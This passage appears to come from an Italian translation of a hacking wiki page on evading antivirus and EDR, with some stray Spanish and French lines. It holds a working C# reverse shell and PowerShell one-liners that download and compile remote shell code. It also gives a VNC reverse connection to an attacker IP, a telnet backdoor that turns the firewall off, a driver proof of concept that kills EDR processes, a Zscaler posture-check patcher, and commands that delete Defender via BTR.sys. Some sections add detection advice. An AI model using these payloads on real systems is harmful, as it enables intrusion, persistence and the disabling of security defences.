4. Esegui il comando fornito apportando le modifiche necessarie: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (il parametro `--pin` imposta il PIN senza usare l’interfaccia grafica).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Tecniche avanzate di evasione

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

L’evasione è un argomento molto complesso: a volte bisogna tenere conto di numerose fonti di telemetria diverse all’interno di un singolo sistema, quindi è praticamente impossibile rimanere completamente inosservati in ambienti maturi.

Ogni ambiente in cui opererai avrà i suoi punti di forza e di debolezza.

Ti consiglio vivamente di guardare questo intervento di [@ATTL4S](https://twitter.com/DaniLJ94) per farti un’idea delle tecniche avanzate di evasione.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Anche questo è un ottimo intervento di [@mariuszbit](https://twitter.com/mariuszbit) sull’evasione in profondità.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Vecchie tecniche**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Verificare quali parti Defender rileva come dannose**

Puoi usare [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), che **rimuove parti del file binario** finché non **individua quale parte Defender** rileva come dannosa e te la segnala.\
Un altro strumento che fa **la stessa cosa è** [**avred**](https://github.com/dobin/avred), che offre il servizio anche sul web all’indirizzo [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Server Telnet**

Fino a Windows 10, tutti i sistemi Windows includevano un **server Telnet** che potevi installare (come amministratore) eseguendo:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Fallo **avviare** all’avvio del sistema e **avvialo** subito:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Cambia la porta Telnet** (per agire con discrezione) e disattiva il firewall:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Scaricalo da: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (ti servono i download dei binari, non il programma di installazione)

**SULL’HOST**: esegui _**winvnc.exe**_ e configura il server:

- Attiva l’opzione _Disabilita icona nella barra delle applicazioni_
- Imposta una password in _Password VNC_
- Imposta una password in _Password di sola visualizzazione_

Quindi, sposta il binario _**winvnc.exe**_ e il file _**UltraVNC.ini**_ **appena** creato all'interno della **vittima**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Connessione inversa**

L'**aggressore** dovrebbe **eseguire sul** proprio **host** il binario `vncviewer.exe -listen 5900` in modo che sia **pronto** a ricevere una **connessione VNC** inversa. Quindi, all'interno della **vittima**: avvia il daemon winvnc `winvnc.exe -run` ed esegui `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**ATTENZIONE:** Per mantenere la furtività, non devi fare alcune cose

- Non avviare `winvnc` se è già in esecuzione, altrimenti verrà visualizzato un [popup](https://i.imgur.com/1SROTTl.png). Verifica se è in esecuzione con `tasklist | findstr winvnc`
- Non avviare `winvnc` senza `UltraVNC.ini` nella stessa directory, altrimenti si aprirà [la finestra di configurazione](https://i.imgur.com/rfMQWcf.png)
- Non eseguire `winvnc -h` per ottenere assistenza, altrimenti verrà visualizzato un [popup](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Scaricalo da: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

All'interno di GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Ora **avvia il listener** con `msfconsole -r file.rc` ed **esegui** il **payload XML** con:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Il Defender attuale terminerà il processo molto rapidamente.**

Per le attività MSBuild caricate da una DLL .NET precompilata anziché compilate inline, vedere [Attività MSBuild .NET precompilate](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Compilare una shell inversa personalizzata

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Prima reverse shell in C#

Compilalo con:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Usala con:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Compilatore C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Download ed esecuzione automatici:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Elenco degli offuscatori C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Uso di Python per un esempio di injector di build:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Altri strumenti

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Altro

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Porta il tuo driver vulnerabile (BYOVD) – Terminare AV/EDR dallo spazio kernel

Storm-2603 ha sfruttato una piccola utilità da console nota come **Antivirus Terminator** per disabilitare le protezioni degli endpoint prima di distribuire il ransomware. Lo strumento include un **proprio driver vulnerabile ma firmato** e ne sfrutta le vulnerabilità per eseguire operazioni privilegiate nel kernel che persino i servizi antivirus Protected-Process-Light (PPL) non possono bloccare.<sup>[[12]](#references)</sup>

Punti chiave
1. **Driver firmato**: il file scritto su disco è `ServiceMouse.sys`, ma il binario è il driver con firma legittima `AToolsKrnl64.sys` di «System In-Depth Analysis Toolkit» di Antiy Labs. Poiché il driver reca una firma Microsoft valida, viene caricato anche quando Driver-Signature-Enforcement (DSE) è abilitato.
2. **Installazione del servizio**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   La prima riga registra il driver come **servizio kernel** e la seconda lo avvia, rendendo `\\.\ServiceMouse` accessibile dallo spazio utente.
3. **IOCTL esposti dal driver**
   | Codice IOCTL | Funzionalità                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Terminare un processo arbitrario tramite PID (usato per terminare i servizi Defender/EDR) |
   | `0x990000D0` | Eliminare un file arbitrario dal disco |
   | `0x990001D0` | Scaricare il driver e rimuovere il servizio |

   Proof of concept C minimale:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Perché funziona**: BYOVD elude completamente le protezioni in modalità utente; il codice eseguito nel kernel può aprire processi *protetti* , terminarli o manomettere oggetti del kernel, indipendentemente da PPL/PP, ELAM o altre funzionalità di protezione avanzata.

Rilevamento / mitigazione
•  Abilitare l'elenco di blocco dei driver vulnerabili di Microsoft (`HVCI`, `Smart App Control`) affinché Windows rifiuti di caricare `AToolsKrnl64.sys`.
•  Monitorare la creazione di nuovi servizi *kernel* e generare un avviso quando un driver viene caricato da una directory accessibile in scrittura a tutti o non presente nell'elenco consentiti.
•  Monitorare gli handle in modalità utente agli oggetti dispositivo personalizzati, seguiti da chiamate sospette a `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Elusione dei controlli di postura di Zscaler Client Connector tramite patch del binario su disco

**Client Connector** di Zscaler applica localmente le regole di postura del dispositivo e si affida a Windows RPC per comunicare i risultati agli altri componenti. Due scelte progettuali deboli rendono possibile un'elusione completa:

1. La valutazione della postura avviene **interamente lato client** (al server viene inviato un valore booleano).
2. Gli endpoint RPC interni verificano soltanto che l'eseguibile che si connette sia **firmato da Zscaler** (tramite `WinVerifyTrust`).<sup>[[11]](#references)</sup>

**Modificando quattro binari firmati su disco** , è possibile neutralizzare entrambi i meccanismi:

| Binario | Logica originale modificata | Risultato |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Restituisce sempre `1`, quindi tutti i controlli risultano conformi |
| `ZSAService.exe` | Chiamata indiretta a `WinVerifyTrust` | Sostituito con NOP ⇒ qualsiasi processo (anche non firmato) può connettersi alle named pipe RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Sostituito con `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Controlli di integrità sul tunnel | Elusione mediante short-circuit |

Estratto minimo del patcher:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Dopo aver sostituito i file originali e riavviato lo stack dei servizi:

* **Tutti** i controlli della postura appaiono **verdi/conformi**.
* I binari non firmati o modificati possono aprire gli endpoint RPC named pipe (ad es. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* L'host compromesso ottiene accesso illimitato alla rete interna definita dai criteri Zscaler.

Questo caso di studio dimostra come le decisioni di attendibilità prese esclusivamente lato client e i semplici controlli delle firme possano essere aggirati con poche modifiche ai byte.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Abuso delle funzionalità attendibili di Microsoft Defender `BTR.sys`

Il driver **Boot-Time Removal** di Defender è un utile termine di paragone rispetto al BYOVD classico. `BTR.sys` è un componente di ripristino legittimo, firmato da Microsoft, privo di bug di corruzione della memoria e di un'interfaccia IOCTL; dopo aver ottenuto l'accesso come amministratore e il privilegio `SeLoadDriverPrivilege`, un operatore può invece contraffare la transazione privata di ripristino e ottenere le operazioni previste sui file e sul registro in Ring 0. Si tratta di una **tecnica per neutralizzare AV/EDR dopo la compromissione, non per ottenere l'accesso iniziale o l'escalation dei privilegi**, e il driver può essere estratto dalla risorsa `BOOTTIMETOOL` del file `MpEngine.dll` del sistema bersaglio, anziché importare un evidente driver di terze parti.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Preparazione del driver monouso

Defender di norma deposita la risorsa come file `[a-z]{8}.sys` casuale e registra un servizio kernel con un nome simile. `DriverEntry` legge il valore `Args` del servizio, apre l'ADS NTFS referenziato, decifra e convalida l'elenco di azioni, scrive i dati di feedback e restituisce `0xC0000056` (`STATUS_DELETE_PENDING`) dopo l'esecuzione corretta, così che il driver venga scaricato invece di rimanere residente. Un servizio contraffatto presenta i seguenti valori caratteristici.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Il flusso `:changelist` contiene un unico blob cifrato con RC4. Le build analizzate riutilizzano una chiave fissa di 256 byte, quindi la cifratura non costituisce un confine di autorizzazione. Un plaintext valido ha un'intestazione globale di 24 byte (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC dell'intestazione e ID di transazione derivato dal payload), seguita da un percorso di feedback UTF-16 con terminazione null e un numero qualsiasi di elementi. Ogni elemento ha un'intestazione di 16 byte (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) più dati specifici dell'azione che terminano con **esattamente quattro byte NUL**. Ogni regione di intestazione/dati viene verificata indipendentemente con il polinomio CRC-32 `0xEDB88320`, lo stato iniziale `0xFFFFFFFF` e **senza XOR finale** (`~CRC32`); lo stato CRC viene azzerato per ogni regione.<sup>[[36]](#references)[[37]](#references)</sup>

Gli ID di azione accettati espongono queste primitive del kernel.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Datos del elemento | Risultato |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Eliminar un archivo, incluso si está bloqueado |
| 2 | `[UTF-16 path]` | Eliminar un directorio vacío |
| 3 | `[Flags][source][destination]` | Sposta un file in un percorso protetto scelto dall’attaccante; una destinazione vuota significa eliminarlo |
| 4 | `[Flags][key path]` | Eliminar recursivamente una clave del registro |
| 5 | `[Flags][key path + "\\" + value]` | Eliminar un valor del registro |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Crea o aggiorna un valore del registro e crea i percorsi di chiave mancanti |

Per le azioni 5 e 6, il separatore chiave/valore nel formato trasmesso è costituito da **due barre rovesciate consecutive**; un percorso formattato secondo le convenzioni non verrà suddiviso correttamente. Il file di feedback rispecchia in gran parte la richiesta, ma i primi quattro byte di dati di ciascun elemento diventano il relativo `NTSTATUS` risultante. Per le azioni 1 e 2, che non hanno un campo di flag iniziale, BTR sposta il percorso nei quattro byte finali riservati per fare spazio a tale stato.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Flusso di lavoro di `BTR_CLI` e finestra di avvio anticipato

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) implementa l'intera catena: estrarre `BTR.sys` da Defender locale, creare `<random>.sys:changelist` e un flusso di feedback, serializzare, calcolare il checksum e crittografare le azioni concatenate, creare direttamente la chiave del Registro di sistema del servizio, quindi chiamare `NtLoadDriver` per `-trigger now` oppure lasciarlo come driver con avvio di sistema per `-trigger boot`. La configurazione diretta del registro evita il normale percorso SCM `CreateServiceW` e quindi **non** genera l'evento ID 7045 di installazione del servizio. Gli artefatti attivati all'avvio possono essere rimossi in seguito con `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` non è utilizzabile perché BTR esegue operazioni di I/O sui file da `DriverEntry` prima che lo stack di archiviazione e il collegamento `SystemRoot` siano pronti. `Start=1` insieme al gruppo ad alta priorità `Boot Bus Extender` viene invece eseguito nella fase 1: NTFS è utilizzabile, ma molti driver di sicurezza ad avvio del sistema e servizi EDR in modalità utente non sono ancora inizializzati. I filtri ad avvio, come `WdFilter`, potrebbero essere già caricati; tuttavia, BTR può rimuoverne i file binari o la configurazione del servizio prima dell'avvio successivo e può eliminare gli eseguibili dei servizi prima che SCM li avvii. ELAM non colma questa lacuna perché BTR viene eseguito dopo la valutazione dei driver di avvio e dispone di una firma Microsoft valida.<sup>[[36]](#references)</sup>

Più azioni vengono eseguite in un'unica transazione. Il PoC antepone l'azione 1 per il percorso hardcoded `\SystemRoot\Temp\BootClean.log`: BTR crea questo log, quindi esegue la propria richiesta di eliminazione e lo rimuove prima di scaricarsi. Questo riduce le prove, mentre salvare il feedback in `<random>.sys:<random>.dat` consente di rimuovere insieme il driver e i due flussi.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Correlazioni di rilevamento ad alto valore

Le regole basate solo sulla firma e la blocklist Microsoft dei driver vulnerabili non contrastano l'abuso delle funzionalità previste di BTR. È preferibile ricorrere a queste correlazioni comportamentali, distinguendo al contempo la normale provenienza da Defender da un processo di avvio arbitrario.<sup>[[36]](#references)</sup>

- **Sysmon 15:** la creazione di `.sys:changelist` è comune a tutte le fasi di preparazione di BTR. Un flusso ADS `.dat` associato allo stesso `.sys` è particolarmente sospetto, perché normalmente Defender colloca il feedback sotto `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 senza System 7045:** correlare la creazione diretta di `HKLM\SYSTEM\CurrentControlSet\Services\<random>` contenente `Args=...:changelist` e `Group=Boot Bus Extender` in assenza di un evento di installazione SCM corrispondente.
- **Sysmon 6 -> 23:** correlare il caricamento di un driver BTR noto da una provenienza non Defender con la successiva eliminazione di file attribuita a `System`/PID 4, soprattutto se riguarda file binari di sicurezza.
- **Sysmon 11 -> 23:** generare un avviso per la rapida creazione e cancellazione di `\SystemRoot\Temp\BootClean.log` da parte di `System`/PID 4.
- Limitare e verificare l'assegnazione/l'abilitazione di `SeLoadDriverPrivilege`; la sola firma Microsoft non basta a garantire l'affidabilità quando il driver di uno strumento di sicurezza viene predisposto da `cmd.exe`, PowerShell o un processo sconosciuto.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Abuso di Protected Process Light (PPL) per manomettere AV/EDR con LOLBIN

Protected Process Light (PPL) applica una gerarchia di firmatari/livelli, in modo che solo i processi protetti di pari o superiore livello possano interferire tra loro. Dal punto di vista offensivo, se puoi avviare legittimamente un eseguibile abilitato per PPL e controllarne gli argomenti, puoi trasformare una funzionalità innocua (ad es. la registrazione nei log) in una primitiva di scrittura vincolata, una primitiva di scrittura basata su PPL contro le directory protette utilizzate da AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Come eseguire un processo come PPL
- L'EXE di destinazione (e tutte le DLL caricate) deve essere firmato con un EKU compatibile con PPL.
- Il processo deve essere creato con CreateProcess usando i flag: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- È necessario richiedere un livello di protezione compatibile con il firmatario del file binario (ad es. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` per i firmatari antimalware, `PROTECTION_LEVEL_WINDOWS` per i firmatari Windows). Se il livello non è corretto, la creazione non andrà a buon fine.

Vedi anche qui un'introduzione più ampia a PP/PPL e alla protezione di LSASS:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Strumenti di avvio
- Helper open source : CreateProcessAsPPL (sélectionne le niveau de protection et transmet les arguments à l’EXE cible) :
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Modèle d’utilisation :

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Primitive LOLBIN : ClipUp.exe
- Il binario di sistema firmato `C:\Windows\System32\ClipUp.exe` avvia un processo autonomo e accetta un parametro per scrivere un file di log in un percorso specificato dal chiamante.
- Lorsqu’il est lancé comme processus PPL, l’écriture du fichier bénéficie de la protection PPL.
- ClipUp non è in grado di analizzare percorsi contenenti spazi; usa i percorsi brevi 8.3 per accedere a posizioni normalmente protette.

Utilitaires pour les chemins courts 8.3
- Afficher les noms courts : `dir /x` dans chaque répertoire parent.
- Déduire le chemin court dans cmd : `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Chaîne d’exploitation (abstraite)
1) Lancez le LOLBIN compatible PPL (ClipUp) avec `CREATE_PROTECTED_PROCESS` à l’aide d’un lanceur (par exemple, CreateProcessAsPPL).
2) Passa l'argomento del percorso del log a ClipUp per forzare la creazione di un file in una directory AV protetta (ad es. Defender Platform). Se necessario, usa i nomi brevi 8.3.
3) Se il binario di destinazione viene normalmente aperto/bloccato dall'AV mentre è in esecuzione (ad es. MsMpEng.exe), pianifica la scrittura all'avvio, prima che l'AV si avvii, installando un servizio ad avvio automatico che venga eseguito in modo affidabile in anticipo. Verifica l'ordine di avvio con Process Monitor (registrazione di avvio).
4) Al riavvio, la scrittura supportata da PPL avviene prima che l'AV blocchi i suoi binari, danneggiando il file di destinazione e impedendo l'avvio.

Exemple d’invocation (chemins masqués/raccourcis pour des raisons de sécurité) :

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Remarques et contraintes
- Non puoi controllare il contenuto scritto da ClipUp, ma solo la posizione; questa tecnica è adatta a danneggiare i file, non a inserirvi contenuti precisi.
- Nécessite des privilèges d’administrateur local/SYSTEM pour installer/démarrer un service, ainsi qu’une fenêtre de redémarrage.
- La tempistica è fondamentale: il file di destinazione non deve essere aperto; l'esecuzione all'avvio evita i blocchi dei file.

Détections
- Creazione di processi di `ClipUp.exe` con argomenti insoliti, soprattutto se avviati da processi padre non standard, durante l'avvio.
- Nuovi servizi configurati per l'avvio automatico di binari sospetti e che si avviano regolarmente prima di Defender/dell'AV. Esamina la creazione o modifica dei servizi prima degli errori di avvio di Defender.
- Monitoraggio dell'integrità dei file nei binari di Defender e nelle directory Platform; creazioni o modifiche inattese di file da parte di processi con flag di processo protetto.
- Telemetria ETW/EDR: cerca processi creati con `CREATE_PROTECTED_PROCESS` e un uso anomalo del livello PPL da parte di binari non AV.

Mitigazioni
- WDAC/Integrità del codice: limita quali binari firmati possono essere eseguiti come PPL e con quali processi padre; blocca l'invocazione di ClipUp al di fuori dei contesti legittimi.
- Gestione dei servizi: limita la creazione e la modifica dei servizi ad avvio automatico e monitora la manipolazione dell'ordine di avvio.
- Assicurati che la protezione antimanomissione di Defender e le protezioni di avvio anticipato siano abilitate; analizza gli errori di avvio che indicano il danneggiamento di un binario.
- Valuta di disabilitare la generazione di nomi brevi 8.3 nei volumi che ospitano strumenti di sicurezza, se compatibile con il tuo ambiente (esegui test approfonditi).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Manomissione di Microsoft Defender tramite dirottamento del collegamento simbolico della cartella della versione della piattaforma

Windows Defender sceglie la piattaforma da cui viene eseguito enumerando le sottocartelle di:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Seleziona la sottocartella con la stringa di versione in ordine lessicografico più alto (ad es. `4.18.25070.5-0`), quindi avvia da lì i processi del servizio Defender (aggiornando di conseguenza i percorsi del servizio e del Registro di sistema). Questa selezione si basa sulle voci delle directory, compresi i punti di analisi delle directory (collegamenti simbolici). Un amministratore può sfruttare questa caratteristica per reindirizzare Defender a un percorso scrivibile da un aggressore e ottenere il sideloading di DLL o interrompere il servizio.<sup>[[21]](#references)[[22]](#references)</sup>

Prerequisiti
- Amministratore locale (necessario per creare directory/collegamenti simbolici nella cartella Platform)
- Possibilità di riavviare il computer o attivare una nuova selezione della piattaforma Defender (riavvio del servizio all'avvio)
- Sono sufficienti gli strumenti integrati (mklink)

Perché funziona
- Defender blocca le scritture nelle proprie cartelle, ma la selezione della piattaforma si basa sulle voci delle directory e sceglie la versione con il nome lessicograficamente più alto senza verificare che il percorso di destinazione rimandi a una posizione protetta/attendibile.

Procedura dettagliata (esempio)
1) Prepara una copia scrivibile della cartella della piattaforma corrente, ad es. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Crea nella cartella Platform un collegamento simbolico a una directory con una versione più recente che punti alla tua cartella:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Attiva la selezione (si consiglia di riavviare il computer):
```cmd
shutdown /r /t 0
```
